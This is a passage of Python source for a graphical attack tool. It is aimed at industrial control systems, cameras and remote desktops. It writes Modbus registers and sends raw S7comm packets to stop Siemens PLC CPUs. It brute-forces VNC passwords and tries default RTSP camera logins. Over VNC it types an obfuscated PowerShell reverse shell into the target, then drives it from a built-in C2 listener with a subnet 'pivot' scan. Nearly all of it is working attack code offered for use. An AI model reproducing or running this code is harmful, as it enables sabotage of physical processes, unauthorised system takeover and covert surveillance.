            self.graph_btn.configure(text="STOP LIVE GRAPH", fg_color="#ff3366")
            self.log("Live Graph started.")
            
            def _graph_loop():
                client = ModbusTcpClient(self.current_target_ip, port=502)
                if client.connect():
                    while self.is_graphing:
                        res = client.read_holding_registers(1, 1, slave=uid)
                        if not res.isError():
                            val = res.registers[0]
                            self.graph_values.append(val)
                            if len(self.graph_values) > 50: self.graph_values.pop(0)
                            
                            self.ax.clear()
                            self.ax.plot(self.graph_values, color='#00ffcc', linewidth=2)
                            self.ax.set_ylim(0, max(max(self.graph_values, default=100) + 10, 100))
                            self.ax.set_title(f"Register 1 Live: {val}", color="white")
                            self.graph_canvas.draw()
                        time.sleep(1)
                client.close()
            threading.Thread(target=_graph_loop, daemon=True).start()

    def full_dump(self):
        if not self.current_target_ip: return
        uid = self.get_unit_id()
        self.status_label.configure(text="Dumping 0-1000 registers...", text_color="#ffcc00")
        self.log("Starting full dump...")
        def _dump():
            try:
                client = ModbusTcpClient(self.current_target_ip, port=502)
                if client.connect():
                    with open(f"modbus_dump_{self.current_target_ip}.csv", "w", newline='') as f:
                        writer = csv.writer(f)
                        writer.writerow(["Address", "Value"])
                        for base in range(0, 1000, 125):
                            res = client.read_holding_registers(base, 125, slave=uid)
                            if not res.isError():
                                for i, val in enumerate(res.registers):
                                    writer.writerow([base + i, val])
                    client.close()
                    self.after(0, lambda: self.status_label.configure(text="Full dump saved to CSV.", text_color="#00ffcc"))
                    self.log("Full dump saved to CSV.")
            except Exception as e:
                self.after(0, lambda e=e: self.status_label.configure(text=f"Dump Error: {e}", text_color="#ff3366"))
                self.log(f"Dump Error: {e}")
        threading.Thread(target=_dump, daemon=True).start()

    def dump_registers(self):
        if not self.current_target_ip: return
        uid = self.get_unit_id()
        self.reg_list.delete(*self.reg_list.get_children())
        try:
            client = ModbusTcpClient(self.current_target_ip, port=502)
            if client.connect():
                res = client.read_holding_registers(0, 10, slave=uid)
                if not res.isError():
                    for i, val in enumerate(res.registers):
                        self.reg_list.insert("", "end", values=(i, val))
                client.close()
        except: pass

    def edit_register(self, event):
        item = self.reg_list.selection()
        if not item: return
        addr = self.reg_list.item(item[0])['values'][0]
        uid = self.get_unit_id()
        new_val = simpledialog.askinteger("Edit", f"New value for Reg {addr}:", parent=self)
        if new_val is not None:
            try:
                client = ModbusTcpClient(self.current_target_ip, port=502)
                if client.connect():
                    client.write_register(addr, new_val, slave=uid)
                    self.reg_list.item(item[0], values=(addr, new_val))
                    self.log(f"Register {addr} set to {new_val}")
                    client.close()
            except: pass

    def s7_stop(self):
        if not self.current_target_ip: return
        self.status_label.configure(text=f"Sending S7 CPU STOP...", text_color="#ff3366")
        self.log("Sending S7 STOP command...")
        def _s7():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(3)
                s.connect((self.current_target_ip, 102))
                cotp_cr = b'\x03\x00\x00\x16\x11\xe0\x00\x00\x00\x01\x00\xc1\x02\x01\x00\xc2\x02\x01\x02\xc0\x01\x09'
                s.send(cotp_cr); s.recv(1024)
                s7_setup = b'\x03\x00\x00\x19\x02\xf0\x80\x32\x01\x00\x00\x00\x01\x00\x08\x00\x00\xf0\x00\x00\x01\x00\x01\x01\xe0'
                s.send(s7_setup); s.recv(1024)
                s7_stop = b'\x03\x00\x00\x21\x02\xf0\x80\x32\x01\x00\x00\x00\x03\x00\x08\x00\x00\x00\x00\x00\x03\x00\x05\x00\x00\x00\x0c\x00\x01\x12\x04\x11\x45\x01\x00\xff\x09\x00\x03\x00\x05\x00'
                s.send(s7_stop); s.recv(1024)
                s.close()
                self.after(0, lambda: self.status_label.configure(text="S7 STOP Command Sent!", text_color="#00ffcc"))
                messagebox.showinfo("S7comm", "CPU Stop packet sent.")
                self.log("S7 STOP Sent successfully.")
            except Exception as e:
                self.after(0, lambda e=e: self.status_label.configure(text=f"S7 Error: {e}", text_color="#ff3366"))
                self.log(f"S7 Error: {e}")
        threading.Thread(target=_s7, daemon=True).start()

    # ==========================================
    # 5. VNC & RTSP & C2 LOGIC
    # ==========================================
    def on_target_select(self, event):
        selected = self.target_list.selection()
        if not selected: return
        item_id = selected[0]
        ip, services = self.target_list.item(item_id)['values']
        self.current_target_ip = ip
        
        if "VNC" in services:
            try: port = int(services.split("VNC(")[1].split(")")[0].split(",")[0])
            except: port = 5900
            self.status_label.configure(text=f"Connecting VNC to {ip}:{port}...", text_color="#ffcc00")
            self.start_vnc(ip, port, item_id)
            
        if "RTSP Camera" in services:
            self.status_label.configure(text=f"Connecting RTSP {ip}...", text_color="#ffcc00")
            self.connect_rtsp(ip)

    def stop_vnc(self):
        self.vnc_running = False
        self.log("Stopping VNC connection...")
        self.status_label.configure(text="VNC Stopped by User.", text_color="#ff3366")

    def start_vnc(self, ip, port=5900, item_id=None):
        if self.vnc_running:
            self.vnc_running = False
            if self.vnc_thread: self.vnc_thread.join(timeout=1)
        self.screenshot_taken = False
        self.vnc_running = True
        self.log(f"Connecting to VNC {ip}:{port}...")
        self.vnc_thread = threading.Thread(target=self.vnc_loop_thread, args=(ip, port, item_id), daemon=True)
        self.vnc_thread.start()

    def vnc_loop_thread(self, ip, port, item_id=None):
        async def run_vnc():
            for pwd in VNC_WORDLIST:
                if not self.vnc_running: break 
                self.log(f"Trying VNC password: '{pwd}'")
                try:
                    async with connect_with_timeout(ip, port, pwd, timeout=5.0) as client:
                        self.vnc_client, self.vnc_loop = client, asyncio.get_running_loop()
                        @client.on_update
                        def update():
                            if self.vnc_queue.full():
                                try: self.vnc_queue.get_nowait()
                                except queue.Empty: pass
                            
                            img = Image.frombytes("RGBA", (client.width, client.height), client.framebuffer)
                            self.vnc_queue.put_nowait(img)
                        
                        self.log(f"[+] VNC CONNECTED: {ip} (Pass: '{pwd}')")
                        self.after(0, lambda p=pwd: self.status_label.configure(text=f"VNC Auth: '{p}'", text_color="#00ffcc"))
                        
                        while self.vnc_running: 
                            await asyncio.sleep(0.1)
                        break 
                except asyncio.TimeoutError:
                    self.log(f"[-] VNC Timeout for {ip} (Pass: '{pwd}')")
                except Exception as e:
                    self.log(f"[-] VNC Failed: {str(e)[:30]}")
            
            self.vnc_client, self.vnc_loop = None, None
            self.log("VNC Thread Closed.")
            
        asyncio.run(run_vnc())

    def connect_rtsp(self, ip):
        self.right_tabview.set("RTSP CCTV") 
        self.cctv_label.configure(text="Connecting to RTSP Stream...")
        self.log(f"Connecting to RTSP {ip}...")
        
        def _grab():
            urls = [f"rtsp://{ip}:554/", f"rtsp://admin:admin@{ip}:554/", f"rtsp://admin:12345@{ip}:554/"]
            for url in urls:
                cap = cv2.VideoCapture(url)
                if cap.isOpened():
                    ret, frame = cap.read()
                    if ret:
                        frame = cv2.cvtColor(frame, cv2.COLOR_BGR2RGB)
                        img = Image.fromarray(frame)
                        
                        canvas_w = self.tab_cctv.winfo_width()
                        canvas_h = self.tab_cctv.winfo_height()
                        if canvas_w > 1 and canvas_h > 1:
                            img = img.resize((canvas_w, canvas_h), Image.Resampling.LANCZOS)
                            
                        self.tk_cctv = ctk.CTkImage(light_image=img, dark_image=img, size=(canvas_w, canvas_h))
                        self.after(0, lambda: self.cctv_label.configure(image=self.tk_cctv, text=""))
                        self.after(0, lambda: self.status_label.configure(text="RTSP Frame Captured!", text_color="#00ffcc"))
                        self.log(f"[+] RTSP Frame Captured from {ip}")
                        
                        if not os.path.exists("screenshots"): os.makedirs("screenshots")
                        img.save(f"screenshots/cctv_{ip}_{datetime.now().strftime('%H%M%S')}.png")
                        self.after(0, self.refresh_gallery)
                        cap.release()
                        return
                cap.release()
            self.after(0, lambda: self.cctv_label.configure(text="RTSP Auth Failed or Stream not found."))
            self.after(0, lambda: self.status_label.configure(text="RTSP Failed.", text_color="#ff3366"))
            self.log("[-] RTSP Failed.")
        threading.Thread(target=_grab, daemon=True).start()

    def toggle_macro_record(self):
        if not self.macro_recording:
            self.macro_recording = True
            self.macro_events = []
            self.status_label.configure(text="Recording Macro...", text_color="#ffcc00")
            self.log("Recording Macro started.")
        else:
            self.macro_recording = False
            self.status_label.configure(text=f"Macro Saved ({len(self.macro_events)} events).", text_color="#00ffcc")
            self.log(f"Macro stopped. {len(self.macro_events)} events saved.")

    def play_macro(self):
        if not self.vnc_client or not self.macro_events: return
        self.status_label.configure(text="Playing Macro...", text_color="#ffcc00")
        self.log("Playing Macro...")
        async def _replay():
            for ev in self.macro_events:
                if ev['type'] == 'mouse_move': await self.vnc_client.mouseMove(ev['x'], ev['y'])
                elif ev['type'] == 'mouse_click':
                    if ev['press']: await self.vnc_client.mousePress(ev['x'], ev['y'], ev['button'])
                    else: await self.vnc_client.mouseRelease(ev['x'], ev['y'], ev['button'])
                elif ev['type'] == 'key':
                    if ev['press']: await self.vnc_client.keyPress(ev['key'])
                    else: await self.vnc_client.keyRelease(ev['key'])
                await asyncio.sleep(ev['delay'])
            self.after(0, lambda: self.status_label.configure(text="Macro Playback Done.", text_color="#00ffcc"))
            self.log("Macro Playback Done.")
        asyncio.run_coroutine_threadsafe(_replay(), self.vnc_loop)

    def trigger_drop_shell(self):
        if not self.vnc_client: return
        lport = self.lport_entry.get().strip()
        if not self.c2_listener:
            self.c2_listener = C2Listener(int(lport), self.log_c2)
            self.c2_listener.start()
            self.left_tabview.set("C2 Listener")
            
        raw_payload = f"$client = New-Object System.Net.Sockets.TCPClient('127.0.0.1',{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"
        obf_payload = obfuscate_payload(raw_payload)
        self.log("Injecting Drop Shell via VNC...")
        self._vnc_type_string("powershell.exe")
        self.after(1500, lambda: self._vnc_type_string(obf_payload))

    def trigger_custom_payload(self):
        if not self.vnc_client: return
        raw_payload = self.payload_text.get("1.0", "end-1c").strip()
        if not raw_payload: return
        obf_payload = obfuscate_payload(raw_payload)
        self.log("Injecting Custom Payload...")
        self._vnc_type_string("powershell.exe")
        self.after(1000, lambda: self._vnc_type_string(obf_payload))

    def _vnc_type_string(self, text):
        async def _type():
            await self.vnc_client.keyPress("Super_L")
            await self.vnc_client.keyPress("r")
            await self.vnc_client.keyRelease("r")
            await self.vnc_client.keyRelease("Super_L")
            await asyncio.sleep(1)
            for char in text:
                await self.vnc_client.keyPress(char)
                await self.vnc_client.keyRelease(char)
            await self.vnc_client.keyPress("Return")
            await self.vnc_client.keyRelease("Return")
        asyncio.run_coroutine_threadsafe(_type(), self.vnc_loop)

    def log_c2(self, text):
        self.after(0, lambda: self.c2_console.insert("end", text + "\n"))
        self.after(0, lambda: self.c2_console.see("end"))

    def send_c2_command(self, event):
        if self.c2_listener:
            cmd = self.c2_entry.get()
            self.c2_entry.delete(0, "end")
            if cmd == "!pivot":
                self.log_c2("[*] Running Internal Subnet Scan (Pivot)...")
                pivot_cmd = "powershell -c \"1..254 | % { if (Test-Connection -ComputerName 192.168.1.$_ -Count 1 -Quiet) { Write-Host 192.168.1.$_ } }\""
                self.c2_listener.send(pivot_cmd)
            else:
                self.c2_listener.send(cmd)

    # ==========================================
    # 6. CANVAS ROUTINES
    # ==========================================
    def get_vnc_coords(self, event):
        if not self.vnc_client: return None, None
        cw, ch = self.vnc_canvas.winfo_width(), self.vnc_canvas.winfo_height()
        if cw <= 1 or ch <= 1: return None, None
        return int(event.x * (self.vnc_client.width / cw)), int(event.y * (self.vnc_client.height / ch))

    def handle_vnc_mouse(self, event, button, is_press):
        if not self.vnc_client: return
        x, y = self.get_vnc_coords(event)
        if x is None: return
        if is_press: asyncio.run_coroutine_threadsafe(self.vnc_client.mousePress(x, y, button), self.vnc_loop)
        else: asyncio.run_coroutine_threadsafe(self.vnc_client.mouseRelease(x, y, button), self.vnc_loop)
        if self.macro_recording: self.macro_events.append({'type': 'mouse_click', 'x': x, 'y': y, 'button': button, 'press': is_press, 'delay': 0.1})

    def handle_vnc_motion(self, event):
        if not self.vnc_client: return
        x, y = self.get_vnc_coords(event)
        if x is None: return
        asyncio.run_coroutine_threadsafe(self.vnc_client.mouseMove(x, y), self.vnc_loop)
        if self.macro_recording: self.macro_events.append({'type': 'mouse_move', 'x': x, 'y': y, 'delay': 0.05})

    def handle_vnc_key(self, event, is_press):
        if not self.vnc_client: return
        if is_press: asyncio.run_coroutine_threadsafe(self.vnc_client.keyPress(event.keysym), self.vnc_loop)
        else: asyncio.run_coroutine_threadsafe(self.vnc_client.keyRelease(event.keysym), self.vnc_loop)
        if self.macro_recording: self.macro_events.append({'type': 'key', 'key': event.keysym, 'press': is_press, 'delay': 0.1})

    def update_vnc_canvas(self):
        try:
            img = self.vnc_queue.get_nowait()
            cw, ch = self.vnc_canvas.winfo_width(), self.vnc_canvas.winfo_height()
            if cw > 1 and ch > 1:
                img = img.resize((cw, ch), Image.Resampling.BILINEAR)
                self.tk_img = ImageTk.PhotoImage(img)
                
                self.vnc_canvas.delete("all") 
                self.vnc_canvas.create_image(0, 0, anchor="nw", image=self.tk_img)
                
                if not self.screenshot_taken:
                    if not os.path.exists("screenshots"): os.makedirs("screenshots")
                    fname = f"screenshots/hmi_{self.current_target_ip}_{datetime.now().strftime('%H%M%S')}.png"
                    img.save(fname)
                    self.screenshot_taken = True
                    self.refresh_gallery()
                    self.log(f"Screenshot saved: {fname}")
        except queue.Empty: pass
        self.after(10, self.update_vnc_canvas)

    def refresh_gallery(self):
        for widget in self.gallery_scroll.winfo_children():
            widget.destroy()
            
        if not os.path.exists("screenshots"): return
        files = [f for f in os.listdir("screenshots") if f.endswith(".png")]
        
        row, col = 0, 0
        for f in files:
            try:
                img = Image.open(os.path.join("screenshots", f))
                img.thumbnail((250, 180))
                tk_img = ImageTk.PhotoImage(img)
                
                lbl = ctk.CTkLabel(self.gallery_scroll, image=tk_img, text=f, compound="top")
                lbl.image = tk_img
                lbl.grid(row=row, column=col, padx=5, pady=5)
                
                col += 1
                if col >= 3: col = 0; row += 1
            except: pass

if __name__ == "__main__":
    print_banner()
    app = VCoreHub()
    app.mainloop()
